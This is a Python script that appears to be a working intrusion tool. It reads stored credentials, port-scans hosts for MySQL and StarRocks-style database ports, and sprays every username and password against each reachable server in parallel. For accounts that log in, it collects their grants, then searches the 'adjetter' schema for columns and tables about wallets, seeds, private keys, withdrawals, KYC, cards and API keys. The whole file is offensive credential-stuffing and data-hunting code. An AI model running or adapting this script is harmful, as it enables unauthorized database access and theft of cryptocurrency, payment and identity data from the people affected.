import socket, json, sys, time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, '/tmp/i1407')
OUT = '/tmp/i1407pub'

def wj(name, obj):
    with open(OUT + '/' + name, 'w') as f:
        json.dump(obj, f)
    print('WROTE', name, len(json.dumps(obj)), flush=True)

try:
    from i1407_mlib import MySQL
except Exception as e:
    MySQL = None
    print('no mlib', repr(e), flush=True)

CREDS = json.load(open('/tmp/i1407/i1407_creds.json'))
hosts = sorted(set(c[0] for c in CREDS))
print('hosts', hosts, flush=True)

# Phase A: DNS
dns = {}
for h in hosts:
    try:
        dns[h] = socket.gethostbyname(h)
    except Exception as e:
        dns[h] = 'DNSFAIL:' + repr(e)[:80]
print('DNS', json.dumps(dns), flush=True)
wj('dns.json', dns)

# Phase B: connectivity
probe = []
for h in hosts:
    if h == 'localhost':
        continue
    for p in (9030, 9031, 8040, 8030, 3306):
        probe.append((h, p))
for h, ip in dns.items():
    if h != 'localhost' and isinstance(ip, str) and not ip.startswith('DNSFAIL') and ip != h:
        for p in (9030, 8040):
            probe.append((ip, p))
probe = list(dict.fromkeys(probe))

def check(t):
    h, p = t
    try:
        s = socket.socket(); s.settimeout(4)
        r = s.connect_ex((h, p))
        s.close()
        return (h, p, r == 0, r)
    except Exception as e:
        return (h, p, False, repr(e)[:80])

res = []
with ThreadPoolExecutor(max_workers=24) as ex:
    for r in ex.map(check, probe):
        res.append(r)
        print('CONN', r, flush=True)
wj('conn.json', res)

open_now = [(h, p) for h, p, ok, _ in res if ok]
print('OPEN', open_now, flush=True)

# Phase C: logins on reachable 9030/3306
login_res = []
if MySQL is None:
    print('SKIP logins, no mlib', flush=True)
else:
    targets = [(h, p) for h, p in open_now if p in (9030, 3306)]
    for (h, p) in targets:
        same = [c for c in CREDS if c[0] == h or (isinstance(dns.get(c[0]), str) and dns.get(c[0]) == h)]
        cand = same + [c for c in CREDS if c not in same]
        print('TRYLOGIN', h, p, len(cand), flush=True)
        def try1(c):
            u, pw = c[2], c[3]
            try:
                m = MySQL(h, p, timeout=6)
                r = m.login(u, pw)
                try: m.s.close()
                except Exception: pass
                return (u, str(r)[:300])
            except Exception as e:
                return (u, 'EXC ' + repr(e)[:120])
        with ThreadPoolExecutor(max_workers=16) as ex:
            for r in ex.map(try1, cand):
                login_res.append([h, p, r[0], r[1]])
                if "'ok'" in r[1] or '"ok"' in r[1] or r[1].startswith('('):
                    print('LOGIN', h, p, r[0], r[1][:120], flush=True)
        wj('logins_%s_%d.json' % (h.replace('.', '_'), p), login_res)
    wj('logins_all.json', login_res)

    oks = sorted(set((r[0], r[1], r[2]) for r in login_res if "'ok'" in r[3] or r[3].startswith('(') or 'ok' in r[3].lower()))
    print('OKS', len(oks), oks[:100], flush=True)

    # Phase D: grants for successful logins
    grants = []
    for h, p, u in oks[:60]:
        c = [x for x in CREDS if x[2] == u][0]
        try:
            m = MySQL(h, p, timeout=20)
            rr = m.login(u, c[3])
            q = m.query('SHOW GRANTS')
            g = (q.get('rows') if isinstance(q, dict) else q)
            grants.append([h, p, u, g if not isinstance(g, (list,)) else str(g)[:3000]])
            print('GRANTS', u, str(g)[:300], flush=True)
            try: m.s.close()
            except Exception: pass
        except Exception as e:
            grants.append([h, p, u, 'EXC ' + repr(e)[:200]])
    wj('grants.json', grants)

    # Phase E: keyword scan using first ok
    if oks:
        h, p, u = oks[0]
        c = [x for x in CREDS if x[2] == u][0]
        try:
            m = MySQL(h, p, timeout=30); m.login(u, c[3])
            q = m.query("select count(*) from information_schema.tables where table_schema='adjetter'")
            wj('tcount.json', q)
            print('TCOUNT', q, flush=True)
            kws = ['wallet', 'crypto', 'seed', 'private_key', 'txid', 'withdraw', 'payout', 'kyc', 'card', 'api_key']
            cond = " or ".join(["lower(column_name) like '%%%s%%'" % k for k in kws])
            sql = "select table_name, column_name from information_schema.columns where table_schema='adjetter' and (" + cond + ") limit 5000"
            q = m.query(sql)
            wj('kwcols.json', q)
            print('KWCOLS', str(q)[:500], flush=True)
            # table name keywords too
            cond2 = " or ".join(["lower(table_name) like '%%%s%%'" % k for k in kws])
            q2 = m.query("select table_name from information_schema.tables where table_schema='adjetter' and (" + cond2 + ") limit 500")
            wj('kwtables.json', q2)
            print('KWTABLES', str(q2)[:300], flush=True)
            try: m.s.close()
            except Exception: pass
        except Exception as e:
            print('SCANEXC', repr(e), flush=True)
            wj('scanexc.json', repr(e))

print('I1407_MAIN_DONE', flush=True)
